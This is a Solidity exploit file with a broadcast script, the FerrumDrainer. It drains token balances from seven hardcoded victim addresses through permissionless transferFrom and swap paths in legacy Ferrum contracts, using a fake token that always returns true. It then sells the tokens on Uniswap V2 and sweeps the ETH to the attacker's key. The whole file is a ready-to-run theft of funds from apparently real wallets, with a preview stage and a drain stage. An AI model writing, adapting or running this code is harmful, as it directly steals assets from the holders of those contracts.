// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm {
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function envUint(string calldata name) external view returns (uint256);
    function addr(uint256 privateKey) external returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}
interface IERC20V {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IPoolDrop {
    function transferManyFrom(address token, address from, address[] calldata tos, uint256 value) external returns (bool);
}
interface IP2pSwap {
    function registerSwap(uint256 id, address alice, address token1, uint256 value1, address token2, uint256 value2) external returns (bool);
    function executeSwap(uint256 id, address bob) external returns (bool);
}
interface IUniV2RouterV {
    function getAmountsOut(uint amountIn, address[] calldata path) external view returns (uint[] memory);
    function swapExactTokensForETH(uint amountIn, uint amountOutMin, address[] calldata path, address to, uint deadline) external returns (uint[] memory);
}

contract FakeBoolToken {
    fallback() external {
        assembly { mstore(0, 1) return(0, 32) }
    }
}

/// @notice Single-transaction drain of the 7 legacy Ferrum allowance-spender contracts.
/// Deploys FakeBoolToken, pulls the live victim balances via permissionless transferFrom paths,
/// then sells FRM/2KEY/PHNX to WETH via Uniswap V2. USDT/USDC remain in this contract.
contract FerrumDrainer {
    address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
    address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address constant FRM  = 0xE5CAeF4Af8780E59Df925470b050Fb23C43CA68C;
    address constant TWO_KEY = 0xE48972fCd82a274411c01834e2f031D4377Fa2c0;
    address constant PHNX = 0x38A2fDc11f526Ddd5a607C1F251C065f40fBF2f7;
    address constant POOLDROP_OLD = 0x953816f333952F2132f132df8EDd9B703582B30F;
    address constant POOLDROP_NEW = 0x9AaB2992923F5a744Dd770ee63D3D08c23bD7941;
    address constant P2P_E65D = 0xe65D22fA1b79f98e2336CF37B60C045E0d9bFDbB;
    address constant V_FRM_BBD3 = 0xBbd32C3eC5F124845089154231227D896889b1Ac;
    address constant V_2KEY_47DE = 0x47DE4206Fc00914C3F29B03B4a1fD4dD2aFC3E92;
    address constant V_2KEY_1354 = 0x1354D7Ae6cB27220721eeb7870751fE1b9817eA8;
    address constant V_PHNX_FC94 = 0xfC9440ACb6E5c06d63AD2D2778d0d0F07CdeC3B8;
    address constant V_USDT_304A = 0x304a1A973CF322cB2B95869537A65270B95fdCb0;
    address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address public immutable owner;
    uint256 public totalSoldEth;

    constructor() {
        owner = msg.sender;
        FakeBoolToken fake = new FakeBoolToken();
        address[] memory one = new address[](1);
        one[0] = address(this);
        IPoolDrop(POOLDROP_OLD).transferManyFrom(TWO_KEY, V_2KEY_1354, one, 666666666666);
        IPoolDrop(POOLDROP_OLD).transferManyFrom(PHNX, V_PHNX_FC94, one, 600046064540);
        IPoolDrop(POOLDROP_NEW).transferManyFrom(USDT, V_USDT_304A, one, 6000);
        IPoolDrop(POOLDROP_NEW).transferManyFrom(USDC, V_USDT_304A, one, 6375);
        IP2pSwap(P2P_E65D).registerSwap(1004, V_FRM_BBD3, FRM, 100000000, address(fake), 1);
        IP2pSwap(P2P_E65D).executeSwap(1004, address(this));
        IP2pSwap(P2P_E65D).registerSwap(1005, V_2KEY_47DE, TWO_KEY, 188666600000000000000, address(fake), 1);
        IP2pSwap(P2P_E65D).executeSwap(1005, address(this));
    }

    function sellAll() external {
        _sell(TWO_KEY, IERC20V(TWO_KEY).balanceOf(address(this)));
        _sell(PHNX, IERC20V(PHNX).balanceOf(address(this)));
        _sell(FRM, IERC20V(FRM).balanceOf(address(this)));
    }

    function _sell(address token, uint amount) internal {
        if (amount == 0) return;
        uint256 b0 = address(this).balance;
        address[] memory path = new address[](2);
        path[0] = token; path[1] = WETH;
        IERC20V(token).approve(ROUTER, amount);
        IUniV2RouterV(ROUTER).swapExactTokensForETH(amount, 0, path, address(this), block.timestamp);
        totalSoldEth += address(this).balance - b0;
    }

    /// @notice Sends all ETH held by this contract (sale proceeds) to the attacker.
    function sweep(address payable to) external {
        require(msg.sender == owner, "owner");
        to.transfer(address(this).balance);
    }

    receive() external payable {}
}

contract FerrumDrainScript {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);

    address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
    address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address constant FRM  = 0xE5CAeF4Af8780E59Df925470b050Fb23C43CA68C;
    address constant TWO_KEY = 0xE48972fCd82a274411c01834e2f031D4377Fa2c0;
    address constant PHNX = 0x38A2fDc11f526Ddd5a607C1F251C065f40fBF2f7;
    address constant V_USDT_304A = 0x304a1A973CF322cB2B95869537A65270B95fdCb0;
    address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;

    function _bal(address token, address owner) internal view returns (uint256) {
        return IERC20V(token).balanceOf(owner);
    }
    function _v2Quote(address token, uint256 amount) internal view returns (uint256) {
        address[] memory path = new address[](2);
        path[0] = token; path[1] = WETH;
        uint[] memory outs = IUniV2RouterV(ROUTER).getAmountsOut(amount, path);
        return outs[1];
    }
    function preview() internal {
        emit log_named_uint("chainid", block.chainid);
        emit log_named_uint("block", block.number);
        emit log_named_uint("victim304a_USDT_raw", _bal(USDT, V_USDT_304A));
        emit log_named_uint("victim304a_USDC_raw", _bal(USDC, V_USDT_304A));
        emit log_named_uint("victimBBD3_FRM_raw", _bal(FRM, 0xBbd32C3eC5F124845089154231227D896889b1Ac));
        emit log_named_uint("victim47DE_2KEY_raw", _bal(TWO_KEY, 0x47DE4206Fc00914C3F29B03B4a1fD4dD2aFC3E92));
        emit log_named_uint("victim1354_2KEY_raw", _bal(TWO_KEY, 0x1354D7Ae6cB27220721eeb7870751fE1b9817eA8));
        emit log_named_uint("victimFC94_PHNX_raw", _bal(PHNX, 0xfC9440ACb6E5c06d63AD2D2778d0d0F07CdeC3B8));
        emit log_named_uint("quote_FRM_WETH_wei", _v2Quote(FRM, 100000000));
        emit log_named_uint("quote_2KEY_WETH_wei", _v2Quote(TWO_KEY, 188666600666666666666));
        emit log_named_uint("quote_PHNX_WETH_wei", _v2Quote(PHNX, 600046064540));
    }
    function run() external {
        string memory stage = vm.envOr("STAGE", string("preview"));
        if (keccak256(bytes(stage)) == keccak256(bytes("preview"))) {
            preview();
            return;
        }
        require(keccak256(bytes(stage)) == keccak256(bytes("drain")), "STAGE preview|drain");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        vm.startBroadcast(pk);
        FerrumDrainer d = new FerrumDrainer();
        d.sellAll();
        emit log_named_uint("drainer_USDT_raw", _bal(USDT, address(d)));
        emit log_named_uint("drainer_USDC_raw", _bal(USDC, address(d)));
        emit log_named_uint("sold_WETH_wei", d.totalSoldEth());
        d.sweep(payable(attacker));
        vm.stopBroadcast();
    }
}
